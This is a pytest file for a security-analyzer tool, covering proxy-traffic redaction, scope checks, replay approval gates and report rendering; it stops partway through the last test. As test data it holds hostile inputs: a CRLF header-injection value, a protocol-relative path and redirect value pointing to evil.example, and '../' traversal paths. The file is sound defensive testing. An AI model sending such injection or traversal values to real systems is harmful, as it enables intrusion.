"""Security Analyzer step 16: proxy intelligence and safety invariants.

Consolidated and re-verified against the current implementation.
Legacy sources:
- tests/test_31_proxy_intelligence_and_proxy_runtime.py
- tests/test_34_safety_invariants_output_normalization.py
"""

from __future__ import annotations

import os
import sys
from collections.abc import Iterator
from pathlib import Path

import pytest

_SRC = Path(__file__).resolve().parents[1] / "src"
for _entry in (str(_SRC), str(_SRC / "riftavyr_evolution" / "python")):
    if _entry not in sys.path:
        sys.path.insert(0, _entry)

from security_analyzer.core import env_loader  # noqa: E402

_SCRUB_PREFIXES = ("RIFTAVYR_", "ACTION_APPROVAL_", "DEDUPE_LLM_", "SECURITY_ANALYZER_")
_SCRUB_SUFFIXES = ("_API_KEY", "_API_BASE")


@pytest.fixture(autouse=True)
def _hermetic_environment() -> Iterator[None]:
    """Scrub RIFTAVYR/provider variables and block fallback .env discovery for every test."""
    saved = dict(os.environ)
    original_fallback_env_files = env_loader._fallback_env_files
    env_loader._fallback_env_files = lambda: []
    for key in list(os.environ):
        if key.startswith(_SCRUB_PREFIXES) or key.endswith(_SCRUB_SUFFIXES):
            del os.environ[key]
    try:
        yield
    finally:
        os.environ.clear()
        os.environ.update(saved)
        env_loader._fallback_env_files = original_fallback_env_files


# ==========================================================================
# Source section 1/2: test_proxy_intelligence__step5.py
# ==========================================================================
# ============================================================================
# merged from test_proxy_intelligence.py
# ============================================================================
import base64  # noqa: E402

from security_analyzer.integrations.proxy.intelligence import (  # noqa: E402
    HistoryFilters,
    inspect_exchange,
    parse_http_message,
    redact_body,
    redact_headers,
    search_history,
)


# ============================================================================
# Merged from legacy tests/test_31_proxy_intelligence_and_proxy_runtime.py
# ============================================================================
def test_redacts_sensitive_headers():
    result = redact_headers({"Authorization": "Bearer abc", "Cookie": "sid=secret",
                             "Content-Type": "application/json"})
    assert result["Authorization"] == "[REDACTED]"
    assert result["Cookie"] == "[REDACTED]"
    assert result["Content-Type"] == "application/json"


def test_redacts_json_secret_fields_and_bounds_body():
    result = redact_body(b'{"username":"alice","access_token":"secret-value"}',
                         "application/json", max_chars=256)
    assert "secret-value" not in result["text"]
    assert "[REDACTED]" in result["text"]
    assert result["sha256"]


def test_parses_response_status_and_length():
    parsed = parse_http_message(
        b"HTTP/1.1 201 Created\r\nContent-Type: text/plain\r\n\r\ncreated",
        response=True,
    )
    assert parsed["status_code"] == 201
    assert parsed["body_bytes"] == 7


def test_rejects_invalid_filter_status():
    with pytest.raises(ValueError):
        HistoryFilters(status_code=99)


class FakeScope:
    def enforce_url(self, url, check_dns=True):
        if "outside.invalid" in url:
            raise PermissionError("out of scope")


class FakeBackend:
    async def list_requests(self, *, limit, filter_query=None):
        return [
            {"id": "1", "method": "GET", "url": "https://in-scope.test/a", "status": 200},
            {"id": "2", "method": "GET", "url": "https://outside.invalid/b", "status": 200},
        ]


@pytest.mark.asyncio
async def test_search_is_scope_filtered_and_reports_legacy_pagination():
    result = await search_history(FakeBackend(), FakeScope(), HistoryFilters(method="GET"),
                                  page_size=50, max_results=20)
    assert [row["id"] for row in result["requests"]] == ["1"]
    assert result["pagination_supported"] is False
    assert result["truncated"] is False


@pytest.mark.asyncio
async def test_inspection_redacts_request_and_response():
    request = (
        b"POST /login HTTP/1.1\r\nHost: in-scope.test\r\n"
        b"Authorization: Bearer abc\r\nContent-Type: application/json\r\n\r\n"
        b'{"password":"p@ss"}'
    )
    response = (
        b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n"
        b"Set-Cookie: sid=abc\r\n\r\n"
        b'{"access_token":"xyz"}'
    )

    class Backend:
        async def get_request(self, request_id):
            return {"id": request_id, "url": "https://in-scope.test/login",
                    "request_raw_b64": base64.b64encode(request).decode(),
                    "response_raw_b64": base64.b64encode(response).decode()}

    result = await inspect_exchange(Backend(), "req-1", FakeScope())
    rendered = str(result)
    assert "p@ss" not in rendered
    assert "xyz" not in rendered
    assert "Bearer abc" not in rendered
    assert result["response"]["status_code"] == 200


# ============================================================================
# merged from test_proxy_step5.py
# ============================================================================
from security_analyzer.integrations.proxy.http_models import HTTPRequest, HTTPResponse  # noqa: E402
from security_analyzer.integrations.proxy.replay_engine import ReplayEngine  # noqa: E402
from security_analyzer.integrations.proxy.request_engine import RequestEngine  # noqa: E402
from security_analyzer.integrations.proxy.request_mutator import RequestMutator  # noqa: E402
from security_analyzer.integrations.proxy.response_analyzer import ResponseAnalyzer  # noqa: E402
from security_analyzer.integrations.proxy.traffic_correlator import TrafficCorrelator  # noqa: E402


def test_unified_request_redacts_secrets_and_fingerprints_stably():
    request = HTTPRequest(
        "get", "https://app.example/items?id=4&access_token=secret",
        headers={"Authorization": "Bearer secret", "Accept": "application/json"},
    )
    rendered = str(request.to_dict())
    assert "secret" not in rendered
    assert request.method == "GET"
    assert request.parameter_names == ["access_token", "id"]
    assert len(request.fingerprint) == 64


def test_request_model_rejects_credential_url_and_header_injection():
    with pytest.raises(ValueError):
        HTTPRequest("GET", "https://user:pass@app.example/")
    with pytest.raises(ValueError):
        HTTPRequest("GET", "https://app.example/", headers={"X-Test": "ok\r\nInjected: yes"})


def test_mutator_preserves_duplicate_query_parameters_and_blocks_secrets():
    original = HTTPRequest("GET", "https://app.example/search?tag=a&tag=b")
    changed = RequestMutator().preview(original, {"query": {"tag": ["c", "d"], "page": 2}})
    assert changed.url.endswith("tag=c&tag=d&page=2")
    with pytest.raises(PermissionError):
        RequestMutator().preview(original, {"query": {"access_token": "secret"}})


def test_mutator_blocks_credential_headers_and_state_changing_methods():
    original = HTTPRequest("GET", "https://app.example/")
    with pytest.raises(PermissionError):
        RequestMutator().preview(original, {"headers": {"Authorization": "Bearer x"}})
    with pytest.raises(PermissionError):
        RequestMutator().preview(original, {"method": "POST"})


def test_mutator_json_body_and_path_are_bounded():
    original = HTTPRequest("GET", "https://app.example/items")
    changed = RequestMutator().preview(
        original, {"path": "/items/2", "json_body": {"name": "test"}}
    )
    assert changed.path == "/items/2"
    assert changed.headers["Content-Type"] == "application/json"
    with pytest.raises(ValueError):
        RequestMutator().preview(original, {"path": "//evil.example"})


class FakePolicy:
    def fingerprint(self):
        return "scope-v1"


class FakeScope__m2:
    policy = FakePolicy()

    def enforce_url(self, url, check_dns=True):
        if "outside.invalid" in url:
            raise PermissionError("out of scope")
        return url


def test_request_engine_scope_fingerprint_and_duplicate_suppression():
    engine = RequestEngine(requests_per_host_per_sec=50, dedupe_ttl_sec=30)
    request = HTTPRequest("GET", "https://app.example/")
    assert engine.validate_scope(request, FakeScope__m2(), "scope-v1") == request.url
    with pytest.raises(PermissionError):
        engine.validate_scope(request, FakeScope__m2(), "changed")
    assert engine.reserve(request, now=100)["duplicate"] is False
    assert engine.reserve(request, now=101)["duplicate"] is True


def test_response_analyzer_detects_rate_limit_waf_and_redirect_scope():
    request = HTTPRequest("GET", "https://app.example/a")
    response = HTTPResponse(429, {
        "Retry-After": "5", "Server": "cloudflare", "CF-Ray": "abc",
        "Location": "https://outside.invalid/login",
    }, b"Request blocked by security policy")
    result = ResponseAnalyzer().analyze(
        request, response, scope_check=lambda url: (_ for _ in ()).throw(PermissionError())
    ).to_dict()
    assert result["rate_limit"]["detected"] is True
    assert result["rate_limit"]["retry_after_seconds"] == 5
    assert result["waf"]["detected"] is True
    assert result["redirect"]["target_in_scope"] is False


def test_response_comparison_ignores_whitespace_and_reports_header_deltas():
    analyzer = ResponseAnalyzer()
    left = HTTPResponse(200, {"Content-Type": "text/html"}, b"<p>hello</p>")
    right = HTTPResponse(200, {"Content-Type": "text/html", "X-Test": "yes"}, b"<p> hello </p>")
    result = analyzer.compare(left, right)
    assert result["body_changed"] is False
    assert result["changed_headers"] == ["x-test"]


class FakeTransport:
    def __init__(self):
        self.calls = 0

    def send(self, **kwargs):
        self.calls += 1
        return {"status_code": 200, "headers": {"Content-Type": "text/plain"},
                "body": b"ok", "body_truncated": False}


def test_replay_engine_uses_transport_and_suppresses_duplicates():
    transport = FakeTransport()
    engine = ReplayEngine(transport=transport, request_engine=RequestEngine(
        requests_per_host_per_sec=50, dedupe_ttl_sec=30
    ))
    request = HTTPRequest("GET", "https://app.example/")
    first = engine.replay(request, scope_engine=FakeScope__m2(), scope_fingerprint="scope-v1")
    second = engine.replay(request, scope_engine=FakeScope__m2(), scope_fingerprint="scope-v1")
    assert first["status"] == "succeeded"
    assert second["status"] == "suppressed_duplicate"
    assert transport.calls == 1


def test_replay_engine_requires_explicit_state_change_approval():
    engine = ReplayEngine(transport=FakeTransport())
    request = HTTPRequest("POST", "https://app.example/", body=b"hello")
    with pytest.raises(PermissionError):
        engine.replay(request, scope_engine=FakeScope__m2(), scope_fingerprint="scope-v1")


def test_traffic_correlator_links_sources_without_secret_values():
    result = TrafficCorrelator().correlate(
        browser_exchanges=[{"method": "GET", "url": "https://app.example/users/123?id=1&token=secret"}],
        proxy_exchanges=[{"method": "GET", "url": "https://app.example/users/456?id=2"}],
        api_endpoints=[{"method": "GET", "url": "https://app.example/users/789?id=3"}],
    )
    assert result["summary"]["correlated_pairs"] == 3
    assert "secret" not in str(result)
    assert all(edge["relation"] == "same_method_host_path" for edge in result["edges"])


def test_cookie_mutation_preview_redacts_cookie_values():
    original = HTTPRequest("GET", "https://app.example/", headers={"Cookie": "sid=old; theme=dark"})
    changed = RequestMutator().preview(original, {"cookies": {"sid": "new", "theme": None}})
    rendered = str(changed.to_dict())
    assert "new" not in rendered and "old" not in rendered
    assert changed.headers["Cookie"] == "sid=new"


def test_adaptive_throttling_increases_after_rate_limit_and_recovers():
    engine = RequestEngine(requests_per_host_per_sec=2, dedupe_ttl_sec=0)
    limited = engine.observe_response("app.example", status_code=429, retry_after_seconds=4)
    assert limited["interval_sec"] == 1.0
    assert limited["blocked_for_sec"] > 0
    recovered = engine.observe_response("app.example", status_code=200)
    assert recovered["interval_sec"] == 0.8


def test_redirect_chain_stops_at_scope_boundary():
    analyzer = ResponseAnalyzer()
    result = analyzer.analyze_redirect_chain(
        "https://app.example/start",
        [
            {"status_code": 302, "location": "/login"},
            {"status_code": 302, "location": "https://outside.invalid/"},
        ],
        scope_check=lambda url: (_ for _ in ()).throw(PermissionError())
        if "outside.invalid" in url else url,
    )
    assert result["hop_count"] == 2
    assert result["stopped_on_scope_boundary"] is True
    assert result["hops"][0]["in_scope"] is True
    assert result["hops"][1]["in_scope"] is False


def test_request_engine_releases_duplicate_reservation_after_transport_failure():
    engine = RequestEngine(dedupe_ttl_sec=30)
    request = HTTPRequest("GET", "https://app.example/fail")
    engine.reserve(request)
    engine.forget(request)
    assert engine.reserve(request)["duplicate"] is False


def test_browser_adapter_creates_metadata_only_exchange():
    from security_analyzer.integrations.proxy.adapters import from_browser_exchange
    exchange = from_browser_exchange({
        "exchange_id": "browser-1", "method": "GET",
        "sanitized_url": "https://app.example/items?id=%5BREDACTED%5D",
        "status_code": 200, "resource_type": "xhr",
    }, identity_id="worker")
    assert exchange.request.source == "browser"
    assert exchange.request.identity_id == "worker"
    assert exchange.response.status_code == 200
    assert exchange.request.body == b""


def test_burp_adapter_parses_and_redacts_exchange_on_serialization():
    import base64

    from security_analyzer.integrations.proxy.adapters import from_burp_exchange
    request = b"GET /?token=secret HTTP/1.1\r\nHost: app.example\r\nAuthorization: Bearer secret\r\n\r\n"
    response = b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\n\r\nok"
    exchange = from_burp_exchange({
        "id": "burp-1", "url": "https://app.example/?token=secret",
        "request_raw_b64": base64.b64encode(request).decode(),
        "response_raw_b64": base64.b64encode(response).decode(),
    })
    rendered = str(exchange.to_dict())
    assert "secret" not in rendered
    assert exchange.response.status_code == 200


def test_openapi_planner_builds_templates_without_sending():
    from security_analyzer.integrations.proxy.api_schema import OpenAPIRequestPlanner
    schema = {
        "openapi": "3.0.0",
        "paths": {
            "/users/{user_id}": {
                "get": {
                    "operationId": "getUser",
                    "parameters": [
                        {"name": "user_id", "in": "path", "required": True, "schema": {"type": "integer"}},
                        {"name": "include", "in": "query", "schema": {"type": "string"}},
                        {"name": "access_token", "in": "query", "schema": {"type": "string"}},
                    ],
                }
            }
        },
    }
    rows = OpenAPIRequestPlanner().build_templates(schema, "https://app.example")
    assert len(rows) == 1
    assert rows[0]["operation_id"] == "getUser"
    assert rows[0]["sent"] is False
    assert "%5BREDACTED%5D" in rows[0]["request"]["url"]


def test_method_discovery_reports_advertised_only():
    from security_analyzer.integrations.proxy.method_discovery import analyze_allowed_methods
    result = analyze_allowed_methods(204, {"Allow": "GET, HEAD, POST, TRACE, DELETE"})
    assert result["safe_methods"] == ["GET", "HEAD"]
    assert result["state_changing_methods"] == ["DELETE", "POST", "TRACE"]
    assert result["probe_sent"] is False


def test_sequence_engine_executes_in_order_and_stops_on_error():
    from security_analyzer.integrations.proxy.sequence import ReplaySequenceEngine
    class FakeReplay:
        def __init__(self): self.calls = []
        def replay(self, request, **kwargs):
            self.calls.append(request.url)
            return {"status": "succeeded", "response": {"status_code": 404 if len(self.calls) == 1 else 200}}
    replay = FakeReplay()
    sequence = ReplaySequenceEngine(replay_engine=replay)
    requests = [
        HTTPRequest("GET", "https://app.example/first"),
        HTTPRequest("GET", "https://app.example/second"),
    ]
    result = sequence.execute(requests, scope_engine=FakeScope__m2(), scope_fingerprint="scope-v1")
    assert result["status"] == "stopped"
    assert result["steps_executed"] == 1


def test_parameter_analyzer_prioritizes_security_relevant_names_without_values():
    from security_analyzer.integrations.proxy.parameter_analysis import ParameterAnalyzer
    result = ParameterAnalyzer().analyze({
        "query": [{"name": "account_id", "value": "123"},
                  {"name": "redirect_uri", "value": "https://evil.example"},
                  {"name": "access_token", "value": "secret"}],
        "body": [{"name": "coupon_code", "value": "FREE"}],
    })
    names = {item["name"] for item in result["candidates"]}
    assert names == {"account_id", "redirect_uri", "coupon_code"}
    assert all(item["value_exposed"] is False for item in result["candidates"])
    assert "secret" not in str(result)


def test_scoped_http_response_adapter_uses_shared_exchange_model():
    from types import SimpleNamespace

    from security_analyzer.integrations.proxy.adapters import from_requests_response
    prepared = SimpleNamespace(
        method="POST", url="https://app.example/api",
        headers={"Authorization": "Bearer secret", "Content-Type": "application/json"},
        body=b'{"name":"alice"}',
    )
    response = SimpleNamespace(
        request=prepared, status_code=201, headers={"Content-Type": "application/json"},
        content=b'{"id":1}', elapsed=SimpleNamespace(total_seconds=lambda: 0.025),
    )
    exchange = from_requests_response(response)
    assert exchange.request.method == "POST"
    assert exchange.response.status_code == 201
    assert exchange.response.elapsed_ms == 25
    assert "secret" not in str(exchange.to_dict())


# ==========================================================================
# Source section 2/2: test_step6_final_reporting__proxy_runtime.py
# ==========================================================================
# ============================================================================
# merged from test_step6_final_reporting.py
# ============================================================================
import json  # noqa: E402
import sys  # noqa: E402
from pathlib import Path  # noqa: E402
from types import ModuleType, SimpleNamespace  # noqa: E402

import pytest  # noqa: E402

from security_analyzer.core.stage_registry import DEFAULT_STAGE_DEFINITIONS  # noqa: E402
from security_analyzer.core.workspace import WorkspaceManager  # noqa: E402
from security_analyzer.reporting import pdf_renderer  # noqa: E402
from security_analyzer.reporting.export_stage import run_report_export_history  # noqa: E402
from security_analyzer.reporting.html_renderer import HtmlRenderer  # noqa: E402
from security_analyzer.reporting.markdown_renderer import MarkdownRenderer, _md_escape  # noqa: E402
from security_analyzer.reporting.pdf_renderer import PdfRenderer  # noqa: E402
from security_analyzer.reporting.report_builder import ReportBuilder  # noqa: E402
from security_analyzer.reporting.sarif_renderer import SarifRenderer  # noqa: E402

BADGES = (
    "AI-Confirmed (replayed evidence)",
    "AI-Flagged — Needs Human Verification",
    "Filtered (low confidence, hidden by default, visible in audit log)",
)


def _workspace(tmp_path: Path) -> WorkspaceManager:
    workspace = WorkspaceManager(project_root=tmp_path)
    workspace.init_scan("https://example.test/?token=topsecret", scan_id="step6")
    return workspace


def test_three_final_review_badges_and_report_projection():
    confirmed = {"finding_id": "f1", "verdict": "CONFIRMED"}
    human = {"finding_id": "f2", "verdict": "LIKELY"}
    filtered = {"finding_id": "f3", "verdict": "LIKELY"}
    assert ReportBuilder._apply_final_review(confirmed, {"final_verdict": "confirmed"})
    assert ReportBuilder._apply_final_review(human, {"final_verdict": "low_confidence"})
    assert not ReportBuilder._apply_final_review(filtered, {"final_verdict": "no_signal"})
    assert confirmed["verification_badge"] == BADGES[0]
    assert human["verification_badge"] == BADGES[1]
    assert filtered["verification_badge"] == BADGES[2]
    assert human["verdict"] == "NEEDS_HUMAN_REVIEW"


def test_provenance_uses_safe_artifact_digest_rerun_and_source_refs(tmp_path):
    workspace = _workspace(tmp_path)
    source = tmp_path / "src" / "example.py"
    source.parent.mkdir(parents=True)
    source.write_text("print('safe')\n", encoding="utf-8")
    workspace.write_json_atomic("artifacts/nuclei.json", {"findings": []})
    workspace.write_json_atomic("verification/evidence/f1.json", {"payload": "proof"})
    workspace.write_json_atomic("intelligence_digest/final_review.json", {"label": "final"})
    workspace.write_json_atomic("agent_runtime/tool_runs/r1/rerun_diff.json", {
        "has_prior_result": True, "record_count_before": 1, "record_count_after": 3,
        "record_count_delta": 2, "new_records_total": 2,
        "resolved_records_total": 0,
        "new_records": [{"id": "new-1"}, {"id": "new-2"}], "resolved_records": [],
    })
    finding = {
        "finding_id": "f1", "scanner_source": "nuclei", "root_cause_id": "rc_1",
        "ai_final_confidence": 0.91,
        "metadata": {
            "source_location": {"path": "src/example.py", "line": 1},
            "tool_artifact_paths": ["artifacts/nuclei.json", "../escape.json"],
        },
        "resolved_evidence": [{
            "evidence_id": "ev1", "artifact_path": "verification/evidence/f1.json",
            "verified_sha256": "a" * 64, "integrity_verified": True,
        }],
    }
    builder = ReportBuilder(workspace)
    provenance = builder._build_finding_provenance(
        finding,
        final_review_artifact={
            "digest_path": "intelligence_digest/final_review.json",
            "final_digest_sha256": "b" * 64,
        },
        reruns_by_finding={"f1": [{
            "tool": "httpx", "target": "https://example.test/api?token=topsecret",
            "reason": "verify the response", "expected_signal": "status remains stable",
            "outcome": "executed", "policy_verdict": "approved",
            "artifacts": ["agent_runtime/tool_runs/r1/rerun_diff.json"],
        }]},
    )
    assert provenance["digest"] == {
        "path": "intelligence_digest/final_review.json", "sha256": "b" * 64,
    }
    assert provenance["source_location"] == {"available": True, "path": "src/example.py", "line": 1}
    assert {row["path"] for row in provenance["tool_artifacts"]} == {
        "verification/evidence/f1.json", "artifacts/nuclei.json",
    }
    assert len(provenance["evidence"]) == 1
    assert provenance["rerun_events"][0]["target"] == "https://example.test/api"
    assert provenance["rerun_events"][0]["diff"] == {
        "has_prior_result": True, "record_count_before": 1, "record_count_after": 3,
        "record_count_delta": 2, "new_records_count": 2, "resolved_records_count": 0,
    }
    assert "topsecret" not in json.dumps(provenance)


def test_safe_artifact_ref_rejects_traversal_absolute_and_symlink(tmp_path):
    workspace = _workspace(tmp_path)
    builder = ReportBuilder(workspace)
    workspace.write_text_atomic("artifacts/real.txt", "x")
    link = workspace.resolve_path("artifacts/link.txt")
    link.symlink_to(workspace.resolve_path("artifacts/real.txt"))
    assert builder._safe_report_artifact_ref("artifacts/real.txt") == "artifacts/real.txt"
    assert builder._safe_report_artifact_ref("../outside.txt") is None
    assert builder._safe_report_artifact_ref(str(workspace.resolve_path("artifacts/real.txt"))) is None
    assert builder._safe_report_artifact_ref("artifacts/link.txt") is None


def test_html_badges_filtered_appendix_privacy_and_cost_transparency():
    report = {
        "target": "https://example.test/path?token=topsecret",
        "summary": {
            "ai_final_review": {"executed": True, "confirmed_count": 1,
                                "low_confidence_count": 1, "no_signal_count": 1,
                                "model_calls": 2},
            "ai_reruns": {"requested": 2, "approved_or_executed": 1,
                          "denied": 1, "pending_approval": 0},
            "ai_usage": {"input_tokens": 10, "output_tokens": 4, "total_tokens": 14,
                         "known_cost_usd": None, "unknown_cost_calls": 2},
            "agent_activity": {"event_total": 7, "error_event_total": 1},
        },
        "confirmed_findings": [{"finding_id": "f1", "title": "Confirmed", "severity": "HIGH",
                                "verdict": "CONFIRMED", "confidence": 0.9,
                                "verification_badge": BADGES[0],
                                "provenance": {"digest": {"path": "digest.json", "sha256": "abc"},
                                               "tool_artifacts": [], "rerun_events": [{
                                                   "tool": "httpx", "target": "https://example.test/api?token=rerunsecret",
                                                   "outcome": "executed", "policy_verdict": "approved",
                                                   "diff": {"has_prior_result": True,
                                                            "record_count_delta": 2,
                                                            "new_records_count": 2,
                                                            "resolved_records_count": 0},
                                               }],
                                               "source_location": {"available": False, "reason": "n/a"}}}],
        "needs_human_review": [{"finding_id": "f2", "title": "Review", "severity": "LOW",
                                "verdict": "NEEDS_HUMAN_REVIEW", "confidence": 0.4,
                                "verification_badge": BADGES[1]}],
        "filtered_findings_audit_index": [{
            "finding_id": "f3", "verification_badge": BADGES[2], "final_confidence": 0.2,
        }],
        "filtered_findings_audit_log": "agent_runtime/ai_final_review_audit.jsonl",
    }
    rendered = HtmlRenderer().render(report)
    for badge in BADGES:
        assert badge in rendered
    assert "<details class='filtered-audit'>" in rendered
    assert "Finding ID" in rendered and "f3" in rendered
    assert "topsecret" not in rendered
    assert "rerunsecret" not in rendered
    assert "Cost not priced" in rendered
    assert "10 / 4 / 14" in rendered
    assert "AI reruns requested" in rendered
    assert "+2 records (2 new, 0 resolved)" in rendered
    assert "event_total" not in rendered


def test_pdf_converts_the_exact_html_string(monkeypatch, tmp_path):
    observed = {}
    class FakeHTML:
        def __init__(self, *, string, base_url):
            observed["string"] = string
            observed["base_url"] = base_url
        def write_pdf(self, destination):
            Path(destination).write_bytes(b"%PDF-1.7 exact html conversion")
    monkeypatch.setitem(sys.modules, "weasyprint", SimpleNamespace(HTML=FakeHTML))
    monkeypatch.setattr(HtmlRenderer, "render", lambda *_: (_ for _ in ()).throw(AssertionError("rerendered")))
    html_content = "<html><body>canonical report</body></html>"
    output = tmp_path / "report.pdf"
    assert PdfRenderer().render({}, output, html_content=html_content) == str(output)
    assert observed["string"] == html_content
    assert output.read_bytes().startswith(b"%PDF-")


def test_pdf_renderer_finds_existing_ucrt64_libraries(monkeypatch, tmp_path):
    dll_directory = tmp_path / "ucrt64" / "bin"
    dll_directory.mkdir(parents=True)
    environment = {"RIFTAVYR_MSYS2_ROOT": str(tmp_path)}
    monkeypatch.setattr(pdf_renderer, "os", SimpleNamespace(name="nt", environ=environment))
    monkeypatch.setattr(pdf_renderer, "platform", SimpleNamespace(machine=lambda: "AMD64"))

    class FakeHTML:
        def __init__(self, **_kwargs):
            assert environment["WEASYPRINT_DLL_DIRECTORIES"] == str(dll_directory)

        def write_pdf(self, destination):
            Path(destination).write_bytes(b"%PDF-1.7")

    monkeypatch.setitem(sys.modules, "weasyprint", SimpleNamespace(HTML=FakeHTML))
    PdfRenderer().render({}, tmp_path / "report.pdf", html_content="<p>Report</p>")


def test_pdf_renderer_honors_explicit_weasyprint_dll_directories(monkeypatch):
    environment = {"WEASYPRINT_DLL_DIRECTORIES": "configured", "RIFTAVYR_MSYS2_ROOT": "relative"}
    monkeypatch.setattr(pdf_renderer, "os", SimpleNamespace(name="nt", environ=environment))
    monkeypatch.setattr(pdf_renderer, "platform", SimpleNamespace(machine=lambda: "AMD64"))

    pdf_renderer._prepare_weasyprint_dlls()

    assert environment["WEASYPRINT_DLL_DIRECTORIES"] == "configured"


def test_pdf_renderer_reports_missing_host_libraries(monkeypatch, tmp_path):
    error = OSError("cannot load Pango")

    def fail_import(_name):
        raise error

    weasyprint = ModuleType("weasyprint")
    monkeypatch.setattr(weasyprint, "__getattr__", fail_import, raising=False)
    monkeypatch.setitem(sys.modules, "weasyprint", weasyprint)

    with pytest.raises(RuntimeError, match="make Pango available") as exc_info:
        PdfRenderer().render({}, tmp_path / "report.pdf", html_content="<p>Report</p>")
    assert exc_info.value.__cause__ is error


def test_pdf_renderer_generates_a_real_pdf_from_canonical_html(tmp_path):
    pytest.importorskip("weasyprint")
    report = {
        "scan_id": "pdf-smoke",
        "target": "https://example.test/",
        "summary": {},
        "confirmed_findings": [],
        "needs_human_review": [],
        "filtered_findings_audit_index": [],
    }
    html_content = HtmlRenderer().render(report)
    output = tmp_path / "report.pdf"
    PdfRenderer().render(report, output, html_content=html_content)
    assert output.read_bytes().startswith(b"%PDF-")


def test_sarif_has_safe_step6_metadata_and_excludes_filtered_records():
    report = {"scan_id": "s", "confirmed_findings": [{
        "finding_id": "f1", "category": "xss", "title": "issue", "severity": "HIGH",
        "verdict": "CONFIRMED", "verification_badge": BADGES[0],
        "ai_final_verdict": "confirmed", "ai_final_confidence": 0.93,
        "root_cause_id": "rc_1", "provenance": {"digest": {"path": "d.json"}},
    }], "needs_human_review": [], "filtered_findings_audit_index": [{"finding_id": "hidden"}]}
    result = SarifRenderer().render(report)["runs"][0]["results"]
    assert len(result) == 1
    props = result[0]["properties"]
    assert props["riftavyrVerificationBadge"] == BADGES[0]
    assert props["riftavyrAiFinalVerdict"] == "confirmed"
    assert props["riftavyrAiFinalConfidence"] == 0.93
    assert props["riftavyrRootCauseId"] == "rc_1"
    assert props["riftavyrProvenance"]["digest"]["path"] == "d.json"


def test_markdown_exec_summary_badges_and_provenance_parity():
    report = {
        "summary": {"ai_final_review": {"confirmed_count": 1, "low_confidence_count": 1,
                                        "no_signal_count": 2},
                    "ai_reruns": {"requested": 2, "approved_or_executed": 1, "denied": 1},
                    "ai_usage": {"input_tokens": 10, "output_tokens": 3, "total_tokens": 13,
                                 "known_cost_usd": None, "unknown_cost_calls": 1}},
        "confirmed_findings": [{"finding_id": "f1", "title": "Issue", "severity": "HIGH",
                                "verdict": "CONFIRMED", "confidence": 0.9, "category": "xss",
                                "verification_badge": BADGES[0], "provenance": {
                                    "digest": {"path": "digest.json", "sha256": "abc"},
                                    "root_cause_id": "rc_1", "rerun_events": [
                                        {"tool": "httpx", "target": "https://example.test/api",
                                         "outcome": "executed", "policy_verdict": "approved",
                                         "diff": {"has_prior_result": True,
                                                  "record_count_delta": 2,
                                                  "new_records_count": 2,
                                                  "resolved_records_count": 0}}]}}],
        "filtered_findings_audit_log": "agent_runtime/ai_final_review_audit.jsonl",
    }
    rendered = MarkdownRenderer().render(report)
    assert _md_escape(BADGES[0]) in rendered
    assert "Final AI digest" in rendered and "rc\\_1" in rendered
    assert "AI rerun" in rendered and "Not priced" in rendered
    assert "Filtered findings (audit only) | 2" in rendered
    assert _md_escape("agent_runtime/ai_final_review_audit.jsonl") in rendered


@pytest.mark.skipif(__import__("importlib.util").util.find_spec("weasyprint") is None, reason="WeasyPrint (reporting extra) is not installed")
def test_export_order_and_pdf_failure_does_not_stop_sarif(monkeypatch, tmp_path):
    workspace = _workspace(tmp_path)
    workspace.write_json_atomic("reports/security_report.json", {
        "schema_version": "1.0", "scan_id": workspace.scan_id,
        "stage_id": "consolidated_reporting", "summary": {}, "coverage": {},
    })
    events = []
    class FakeHTMLRenderer:
        def render(self, report):
            events.append("html")
            return "<html>canonical</html>"
    class FakePdfRenderer:
        def render(self, report, destination, *, html_content=None):
            events.append("pdf")
            assert html_content == "<html>canonical</html>"
            raise RuntimeError("PDF dependencies missing")
    class FakeSarifRenderer:
        def render(self, report):
            events.append("sarif")
            return {"version": "2.1.0", "runs": []}
    monkeypatch.setattr("security_analyzer.reporting.export_stage.HtmlRenderer", FakeHTMLRenderer)
    monkeypatch.setattr("security_analyzer.reporting.pdf_renderer.PdfRenderer", FakePdfRenderer)
    monkeypatch.setattr("security_analyzer.reporting.export_stage.SarifRenderer", FakeSarifRenderer)
    stage = next(d for d in DEFAULT_STAGE_DEFINITIONS if d.stage_id == "report_export_history")
    ctx = SimpleNamespace(workspace=workspace, config={"output_root": "output"}, baseline_scan_id=None)
    result = run_report_export_history(ctx, stage)
    manifest = workspace.read_json("reports/export_manifest.json")
    assert result.status.value == "PARTIAL"  # a failed PDF export is a material skip, but SARIF still ran
    assert events == ["html", "pdf", "sarif"]
    assert workspace.resolve_path("reports/security_report.html").read_text() == "<html>canonical</html>"
    assert workspace.resolve_path("reports/security_report.sarif.json").is_file()
    assert any(item.startswith("pdf: RuntimeError") for item in manifest["skipped"])
    assert [row["name"] for row in manifest["exports"][:2]] == ["html", "sarif"]


# ============================================================================
# merged from test_step6_proxy_runtime.py
# ============================================================================
import asyncio  # noqa: E402

from security_analyzer.integrations.proxy.service import ProxyService  # noqa: E402


class _Policy:
    def fingerprint(self):
        return "scope-fingerprint"


class _Scope:
    policy = _Policy()

    def enforce_url(self, url, *, check_dns=True):
        if not url.startswith("https://allowed.example/"):
            raise PermissionError("out of scope")


class _PagedClient:
    def __init__(self, pages):
        self.pages = pages

    async def list_requests_page(self, *, limit, offset, cursor):
        key = cursor or f"offset:{offset}"
        return self.pages[key]


class _Workspace:
    def append_jsonl(self, relative, payload):
        return None


class _LegacyClient:
    async def list_requests(self, *, limit, filter_query):
        return [{
            "id": "legacy-1", "method": "GET",
            "url": "https://allowed.example/legacy",
        }]


def _row(request_id: str, host: str = "allowed.example") -> dict:
    return {
        "id": request_id, "method": "GET",
        "url": f"https://{host}/{request_id}",
        "status": 200, "length": 12, "time": "2026-11-30T12:00:00Z",
    }


def test_proxy_service_collects_burp_pages_with_explicit_completion():
    client = _PagedClient({
        "offset:0": {"requests": [_row("r1"), _row("r2")], "next_cursor": "c1", "has_more": True},
        "c1": {"requests": [_row("r3")], "next_cursor": None, "has_more": False},
    })
    service = ProxyService(client, workspace=_Workspace())
    result = asyncio.run(service.list_requests_paginated(
        scope_engine=_Scope(), scope_fingerprint="scope-fingerprint",
        page_size=2, max_results=10,
    ))
    assert result["complete"] is True
    assert result["pagination_supported"] is True
    assert [row["request_id"] for row in result["requests"]] == ["r1", "r2", "r3"]


def test_proxy_service_never_claims_complete_for_legacy_burp_bridge():
    service = ProxyService(_LegacyClient(), workspace=_Workspace())
    result = asyncio.run(service.list_requests_paginated(
